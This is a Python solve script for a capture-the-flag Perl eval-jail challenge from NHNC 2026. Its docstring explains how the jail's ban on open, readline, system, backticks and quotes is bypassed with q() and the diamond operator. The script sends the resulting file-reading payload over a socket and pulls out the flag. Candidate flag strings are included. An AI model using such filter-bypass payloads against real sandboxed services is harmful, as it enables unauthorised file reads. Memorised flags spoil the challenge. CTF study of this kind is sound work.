#!/usr/bin/env python3
"""
Camel rider (Frank, 500 pts) - NHNC 2026

Perl `eval`-style jail. Bans open/readline/system/backticks/qx (returns
"Meow") and filters quotes/backticks. Bypass: use `q(...)` instead of
quotes, and the diamond `<>` operator's IMPLICIT read from @ARGV instead
of an explicit open()/readline() call - neither `open` nor `readline` nor
a quote character ever appears in the payload.

Winning payload:
    @ARGV=q(flag.txt);print <>

Usage:
    python3 solve.py <host> <port>

The instancer at http://chal3.teagod.tech:14514 mints a fresh, short-lived
`nc chal3.teagod.tech <port>` instance per POST /create - get a live
host/port from there before running this.

NOTE (decoy trap): this jail returns a DIFFERENT flag.txt-shaped string on
most fresh instances/reads (e.g. NHNC{nf8fnibf2fhiqfwbqubYmoyt3191qv3rs}
vs the accepted NHNC{Nf8fnibf7fhiqfwbqubZmoyt6191qv3ri}) - only the string
the operator actually submitted and CTFd accepted is the real flag. Do
not trust an automated re-run's output as the flag without a fresh
platform-side accept.
"""
from __future__ import annotations

import re
import socket
import sys
import time

FLAG_RE = re.compile(r"NHNC\{[^}]+\}")
PAYLOAD = "@ARGV=q(flag.txt);print <>"


def recv_until_idle(sock: socket.socket, idle: float = 0.5, total: float = 5.0) -> bytes:
    sock.setblocking(False)
    chunks: list[bytes] = []
    end = time.time() + total
    idle_end = time.time() + idle
    while time.time() < end and time.time() < idle_end:
        try:
            data = sock.recv(4096)
        except BlockingIOError:
            time.sleep(0.02)
            continue
        if not data:
            break
        chunks.append(data)
        idle_end = time.time() + idle
    sock.setblocking(True)
    return b"".join(chunks)


def main(argv: list[str]) -> int:
    if len(argv) != 3:
        print(f"usage: {argv[0]} <host> <port>", file=sys.stderr)
        return 2
    host, port = argv[1], int(argv[2])

    with socket.create_connection((host, port), timeout=8) as sock:
        recv_until_idle(sock, idle=0.4, total=3)  # drain banner
        sock.sendall(PAYLOAD.encode() + b"\n")
        data = recv_until_idle(sock, idle=0.7, total=5).decode("utf-8", "replace")

    match = FLAG_RE.search(data)
    if not match:
        print(data)
        return 1
    print(match.group(0))
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
